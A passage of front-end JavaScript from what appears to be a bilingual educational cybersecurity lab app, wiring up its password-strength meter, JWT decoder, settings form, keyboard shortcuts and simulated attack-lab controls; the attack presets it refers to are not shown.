    chip.className = `chip ${{ weak: "c-red", moderate: "c-amber", strong: "c-cyan", very_strong: "c-green" }[code]}`;
    const meter = $("#pwdMeter");
    meter.style.width = `${Math.min(100, (d.entropy_bits / 100) * 100)}%`;
    meter.style.background = color;
    const crack = state.lang === "ar" ? d.crack_time_gpu_ar || d.crack_time_gpu : d.crack_time_gpu;
    $("#pwdMetricsBox").innerHTML = [
      [t("pwd_length"), d.length],
      [t("pwd_pool"), d.pool_size],
      [t("pwd_entropy"), t("pwd_bits", { n: d.entropy_bits })],
      [t("pwd_crack"), `${crack} · ${t("pwd_crack_note")}`],
    ].map(([k, v]) => `<span class="k">${esc(k)}</span><span class="v">${esc(v)}</span>`).join("");
    const list = state.lang === "ar" ? d.weaknesses_ar || d.weaknesses : d.weaknesses;
    $("#pwdWeaknessList").innerHTML = list.length ? list.map((w) => `<li>${esc(w)}</li>`).join("") : `<li class="ok">✓ ${esc(t("pwd_no_weak"))}</li>`;
  }

  async function runJwt() {
    const data = await api("/api/net/crypto", { mode: "jwt", token: $("#jwtInput").value, secret: $("#jwtSecret").value });
    state.cache.jwt = data;
    renderJwt();
  }
  function renderJwt() {
    const d = state.cache.jwt;
    if (!d) return;
    const wb = $("#jwtWarnBanner");
    if (!d.ok) {
      wb.className = "banner danger";
      wb.textContent = errText(d);
      $("#jwtHeaderOut").textContent = "{}";
      $("#jwtPayloadOut").textContent = "{}";
      return;
    }
    $("#jwtHeaderOut").textContent = JSON.stringify(d.header, null, 2);
    $("#jwtPayloadOut").textContent = JSON.stringify(d.payload, null, 2);
    const warns = (state.lang === "ar" ? d.warnings_ar : d.warnings) || [];
    const lines = warns.map((w, i) => `${(d.warning_levels || [])[i] === "high" || (d.warning_levels || [])[i] === "critical" ? "⚠" : "•"} ${esc(w)}`);
    if (d.signature_valid === true) lines.unshift(`✓ ${esc(t("jwt_sig_valid"))}`);
    else if (d.signature_valid === false) lines.unshift(`✗ ${esc(t("jwt_sig_invalid"))}`);
    const times = Object.entries(d.times || {}).map(([k, v]) => `${k}: ${v}`).join(" · ");
    if (times) lines.push(`<span dir="ltr">${esc(t("jwt_times", { list: times }))}</span>`);
    const levels = d.warning_levels || [];
    const severe = levels.some((l) => l === "high" || l === "critical") || d.signature_valid === false;
    wb.className = `banner ${severe ? "danger" : warns.length ? "warn" : "ok"}`;
    wb.innerHTML = lines.length ? lines.join("<br>") : esc(t("jwt_no_issue"));
  }

  function rerenderTools() {
    renderNet();
    renderScan();
    renderTls();
    renderHash();
    renderPwd();
    renderJwt();
  }

  /* ================================================================ settings */
  const CFG_FIELDS = { cfgCollegeEn: "college_en", cfgCollegeAr: "college_ar", cfgDeptEn: "department_en", cfgDeptAr: "department_ar", cfgStudentEn: "student_en", cfgStudentAr: "student_ar", cfgStageEn: "stage_en", cfgStageAr: "stage_ar", cfgDefaultLang: "default_lang" };
  function populateSettings() {
    for (const [id, key] of Object.entries(CFG_FIELDS)) $("#" + id).value = state.cfg[key] ?? "";
  }
  async function saveSettings(e) {
    e.preventDefault();
    const body = { ...state.cfg };
    for (const [id, key] of Object.entries(CFG_FIELDS)) body[key] = $("#" + id).value.trim();
    const data = await api("/api/config", body);
    if (data && data.ok !== false && data.college_en !== undefined) {
      state.cfg = data.config || data;
      populateSettings();
      renderBranding();
      toast(t("toast_settings_saved"), "ok");
    } else if (data && data.ok !== false && data.config) {
      state.cfg = data.config;
      populateSettings();
      renderBranding();
      toast(t("toast_settings_saved"), "ok");
    } else toast(t("toast_settings_fail", { msg: errText(data) }), "bad");
  }
  function renderShortcuts() {
    const rows = [["1 – 6", t("sc_views")], ["L", t("sc_lang")], ["T", t("sc_theme")], ["A", t("sc_attack")], ["Esc", t("sc_esc")]];
    $("#shortcutList").innerHTML = rows.map(([k, v]) => `<span class="k"><kbd>${esc(k)}</kbd></span><span class="v">${esc(v)}</span>`).join("");
  }

  /* ================================================================ event wiring */
  function onClick(e) {
    const el = e.target.closest("button, [data-view], [data-lang]");
    if (!el) return;
    const d = el.dataset;
    if (d.view) return switchView(d.view);
    if (d.lang) return applyLanguage(d.lang);
    if (d.openLab) { switchView("lab"); return selectLab(d.openLab); }
    if (d.lab) return selectLab(d.lab);
    if (d.tool) return selectTool(d.tool);
    if (d.sqliPreset) {
      const [u, p] = SQLI_PRESETS[d.sqliPreset];
      $("#sqliUsername").value = u;
      $("#sqliPassword").value = p;
      state.sqliLast = null;
      return renderSqliResult();
    }
    if (d.xssPreset) { $("#xssPayload").value = XSS_PRESETS[d.xssPreset]; return; }
    if (d.xssView) { state.xssView = d.xssView; return renderXssSource(); }
    if (d.scanTarget) {
      let ip = d.scanTarget;
      if (ip === "local") ip = state.health?.local_ip || "127.0.0.1";
      if (ip === "gateway") {
        const gw = (state.cache.net?.interfaces || []).map((i) => i.Gateway).find((g) => g && g !== "N/A");
        if (!gw) { toast(t("no_gateway"), "bad"); return; }
        ip = gw;
      }
      $("#scanTargetIp").value = ip;
      return;
    }
    if (d.tls) { $("#tlsDomainInput").value = d.tls; return runTls(); }
    if (d.pwd) { $("#pwdTestInput").value = d.pwd; return runPwd(); }
    if (d.sevFilter) { state.sevFilter = d.sevFilter; return renderFindings(); }
    if (d.finding) return openFix(d.finding);
    if (d.historyOpen) { const a = state.history.find((h) => h.audit_id === d.historyOpen); if (a) { renderAudit(a, true); switchView("auditor"); } return; }
    if (d.historyPrint) { const a = state.history.find((h) => h.audit_id === d.historyPrint); if (a) printReport(a); return; }
    if (d.quizOpt !== undefined) return answerQuiz(Number(d.quizOpt));
    if (d.copy) { copyText(d.copy).then((ok) => toast(ok ? t("copied") : t("copy_failed"), ok ? "ok" : "bad")); return; }
    if (el.id === "btnLaunchAttack") return labAction();
    if (el.id === "confirmOk") return clearHistory();
    switch (d.action) {
      case "go-lab": switchView("lab"); return;
      case "go-audit": return runAudit();
      case "go-audit-view": return switchView("auditor");
      case "go-toolkit": return switchView("toolkit");
      case "run-audit": return runAudit();
      case "download-ps1": return downloadPs1();
      case "print-report": return printReport();
      case "toggle-theme": return applyTheme(currentTheme() === "light" ? "dark" : "light");
      case "close-modal": case "close-confirm": return closeModals();
      case "copy-fix": {
        copyText($("#modalFixCmd").textContent).then((ok) => { $("#copyFixText").textContent = ok ? t("copied") : t("copy_failed"); });
        return;
      }
      case "clear-history": return confirmClear();
      case "refresh-net": return loadNetSnapshot();
      case "run-scan": return runScan();
      case "run-tls": return runTls();
      case "run-hash": return runHash();
      case "run-jwt": return runJwt();
      case "sample-jwt": $("#jwtInput").value = SAMPLE_JWT; $("#jwtSecret").value = "cybershield-demo-secret"; return runJwt();
      case "quiz-next": { const q = quizState(state.lab); q.idx++; q.chosen = undefined; saveProgress(); return renderQuiz(); }
      case "quiz-retry": { state.progress.quiz[state.lab] = { idx: 0, answers: [] }; saveProgress(); renderQuiz(); return renderOverview(); }
      case "reset-quiz": {
        state.progress.quiz[state.lab] = { idx: 0, answers: [] };
        window.MISSIONS[state.lab].forEach((m) => delete state.progress.missions[m.id]);
        saveProgress();
        renderMissions(); renderQuiz(); renderOverview();
        return;
      }
    }
  }

  function onChange(e) {
    const input = e.target;
    if (input.dataset && input.dataset.def) {
      const id = input.dataset.def;
      state.defense[state.lab][id] = input.checked;
      window.LabCanvas.setDefense(state.defense[state.lab]);
      const meta = window.LAB_META[state.lab].defenses.find((x) => x.id === id);
      addLog(input.checked ? "allow" : "alert", input.checked ? t("log_def_on", { name: L(meta.name) }) : t("log_def_off", { name: L(meta.name) }));
      state.ddosHold = 0;
      state.sqliLast = null;
      renderDefenseToggles();
      updateLabUI();
      renderSqliResult();
      const fresh = $(`[data-def="${id}"]`);
      if (fresh) fresh.focus();
    }
  }

  function onKey(e) {
    if (e.key === "Escape") { closeModals(); return; }
    const tag = (e.target.tagName || "").toLowerCase();
    if (tag === "input" || tag === "textarea" || tag === "select" || e.ctrlKey || e.metaKey || e.altKey) {
      if (e.key === "Enter" && tag === "input") {
        const map = { scanTargetIp: runScan, tlsDomainInput: runTls, jwtInput: runJwt, jwtSecret: runJwt, hashExpectedInput: runHash, sqliUsername: runSqli, sqliPassword: runSqli, xssPayload: () => runXss(), mitmPass: runMitm };
        if (map[e.target.id]) { e.preventDefault(); map[e.target.id](); }
      }
      return;
    }
    if (!$("#fixModal").classList.contains("hidden") || !$("#confirmModal").classList.contains("hidden")) return;
    if (/^[1-6]$/.test(e.key)) switchView(VIEWS[Number(e.key) - 1]);
    else if (e.key === "l" || e.key === "L") applyLanguage(state.lang === "ar" ? "en" : "ar");
    else if (e.key === "t" || e.key === "T") applyTheme(currentTheme() === "light" ? "dark" : "light");
    else if ((e.key === "a" || e.key === "A") && state.view === "lab") labAction();
  }

  function startClock() {
    const tick = () => {
      $("#liveClock").textContent = new Date().toLocaleTimeString(state.lang === "ar" ? "ar-IQ-u-nu-latn" : "en-GB", { hour12: false });
    };
    tick();
    setInterval(tick, 1000);
  }

  /* ================================================================ boot */
  async function boot() {
    document.addEventListener("click", onClick);
    document.addEventListener("change", onChange);
    document.addEventListener("keydown", onKey);
    window.addEventListener("message", onXssMessage);
    $("#sqliUsername").addEventListener("input", () => { state.sqliLast = null; updateSqlPreview(); });
    $("#sqliPassword").addEventListener("input", () => { state.sqliLast = null; updateSqlPreview(); });
    $("#pwdTestInput").addEventListener("input", schedulePwd);
    $("#findingSearch").addEventListener("input", (e) => { state.search = e.target.value; renderFindings(); });
    $("#settingsForm").addEventListener("submit", saveSettings);
    $$(".modal").forEach((m) => m.addEventListener("click", (e) => { if (e.target === m) closeModals(); }));

    window.LabCanvas.init($("#topologyCanvas"), $("#trafficChartCanvas"));
    applyTheme(currentTheme(), false);
    window.LabCanvas.onStats(onStats);
    $("#sqliUsername").value = SQLI_PRESETS.admin[0];
    $("#sqliPassword").value = SQLI_PRESETS.admin[1];
    $("#xssPayload").value = XSS_PRESETS.alert;

    const [cfg, health] = await Promise.all([api("/api/config"), api("/api/health")]);
    state.cfg = cfg && cfg.college_en !== undefined ? cfg : {};
    state.health = health && health.status === "ok" ? health : null;
    populateSettings();
    let lang = state.cfg.default_lang || "en";
    try { lang = localStorage.getItem("cybershield.lang") || lang; } catch { /* ignore */ }

    selectLab("ddos", false);
    applyLanguage(lang, false);
    startClock();
    const initial = (location.hash || "").slice(1);
    switchView(VIEWS.includes(initial) ? initial : "overview", false);
    addLog("info", t("log_loaded", { lab: L(window.LAB_META.ddos.name), mode: t("log_mode_def") }));
    loadHistory();
    runPwd();
  }

  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", boot);
  else boot();
})();
